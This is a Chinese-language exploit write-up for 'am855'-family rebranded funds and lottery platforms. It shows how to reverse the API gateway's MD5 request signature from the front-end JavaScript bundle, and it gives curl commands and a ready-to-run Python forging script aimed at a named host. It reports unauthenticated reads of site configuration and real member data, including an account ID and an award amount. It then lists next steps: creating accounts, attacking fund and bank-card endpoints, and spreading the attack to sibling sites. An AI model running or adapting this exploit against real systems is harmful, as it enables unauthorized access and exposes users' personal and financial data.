# am855 系换皮资金盘：/tools/_ajax 网关签名离线伪造 → 免登录读配置与真实会员数据

## 1. 前置条件
- 目标为 am855 系（或同构建换皮）资金/彩票平台，前端 Vue3+Vite，注册页 `/register?key=<数字>`。
- API 走网关口（本例 :8760），路径 `/tools/_ajax/<Action>`，Content-Type: application/json。
- 无需账号：只要目标公开可访问。
- 需要能读到前端 bundle 里的签名函数（通常在懒加载 `assets/services-<hash>.js`）。

## 2. 逆向签名（从 bundle 取算法）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36'
# 1) 首页拿入口 js
curl -sk -A "$UA" https://<host>:<port>/register?key=<key> | grep -oE '/assets/index-[A-Za-z0-9_-]+\.js'
# 2) 入口 js 里 grep 出 chunk，下载 services-*.js
curl -sk -A "$UA" https://<host>:<port>/assets/index-<hash>.js | grep -oE 'assets/[A-Za-z0-9_.-]+\.js' | sort -u
curl -sk -A "$UA" -o services.js https://<host>:<port>/assets/services-<hash>.js
# 3) 定位签名函数
grep -oE '.{80}replace\("2","B"\).{80}' services.js
grep -oE '_i\([a-z,]+\)\{return.{40}' services.js
```
实测到的算法（am855 系）：
```
wi(s) = s.replace("2","B").replace("7","G")
key   = String(Date.now()) + <随机数字串>          # 客户端生成 encryKey（服务端不校验来源）
encryValue = md5( host + "/tools/_ajax/" + Action + wi(key) )
```
> host 只含域名（不含协议/端口），Action 为路径末段，如 `getNewestBonusList`。不同换皮站 wi 字符替换表可能不同，务必从各自 bundle 复核，别照抄。

## 3. 复现脚本（sign.py）
```python
#!/usr/bin/env python3
import sys, time, random, hashlib, json, urllib.request, ssl
HOST = "gtnsfxnv-hf332com.xyz:8760"     # 域名:端口（按请求 Host 原样；不通时改纯域名）
def wi(s): return s.replace("2", "B").replace("7", "G")
def sign(action):
    key = str(int(time.time() * 1000)) + str(random.randint(100000, 999999))
    return key, hashlib.md5((HOST + "/tools/_ajax/" + action + wi(key)).encode()).hexdigest()
def call(action, body=None):
    k, v = sign(action)
    data = json.dumps({**(body or {}), "encryKey": k, "encryValue": v}).encode()
    req = urllib.request.Request(f"https://{HOST}/tools/_ajax/{action}", data=data,
        headers={"Content-Type": "application/json"})
    ctx = ssl._create_unverified_context()
    return action, urllib.request.urlopen(req, context=ctx, timeout=15).read().decode()
if __name__ == "__main__":
    for a in <REDACTED>[1:] or ["getSiteInitData"]:
        print(call(a))
```
用法：
```bash
python3 sign.py getSiteInitData getMemberRegisterList getNewestBonusList
```

## 4. 判据
- 网关在、签名被接受：`200 {"code":"success","data":{...}}`。
- 配置/业务类 Action 免登录可读：
  - `getSiteInitData` → success，返 `backData.floatingList` 等站点初始化配置。
  - `getMemberRegisterList` → success，泄露注册规则/配置。
  - `getNewestBonusList` → success，泄露真实中奖会员数据（`accountId=443984069`、`awardAmount="155.20"`、`userLevel="VIP5"`）—— 真实业务数据，非模板。
- 资金类 Action 有会话鉴权（访问控制边界）：`getUserBanlance`/`getThirdPayInfo`/`cache`/`getWithdrawInfo` → `200 {"code":"nologin","msg":"未登录访问需登录信息"}`。
  ⇒ 结论：网关层访问控制只靠弱可复算签名，配置/查询类 Action 未再校验会话，构成 broken access control。

## 5. 后续利用方向
1. 用同一签名打 `guestRegister`/`login`/`save` 尝试建号 → 拿到会话后再打资金面 Action（`getUserBanlance`/`getThirdPayInfo`/`isGetBindUrl`/`member/setBankcard`/`setUSDT`/`setAlipay`/`yuebaoToBankApply`），审计越权/篡改。
2. 全量枚举 bundle 内 79 个 Action，把「无 nologin」的挑出来（免登录面）与「有 nologin」的分层标注。
3. 同族扩散：旧主域 HTML 的 `pcDomains` 列表 + 证书/构建哈希枚举兄弟站，验证签名算法是否全族通用。

## 6. 失败常见原因
- 只下了 index.js：签名函数在懒加载 chunk（services-*/vendor-*），必须抓齐。
- HOST 写错：必须与请求 Host 一致（域名，不含协议；带端口时先按「域名:端口」试，再按纯域名试）。
- Action 大小写/路径错：路径前导 `/tools/_ajax/` 要原样拼入 md5。
- wi 替换表照抄：不同换皮站可能不同，回读它自己的 bundle。
- 拿回 `{"code":"error","msg":"服务器内部错误"}`：多半是签名不匹配（wi 或 host 拼法不对），不是端点无效。
- DNS 被 fake-ip 劫持/代理回 SPA 外壳：加 `--noproxy '*'`，必要时 `--resolve` 钉源站 IP，固定 UA。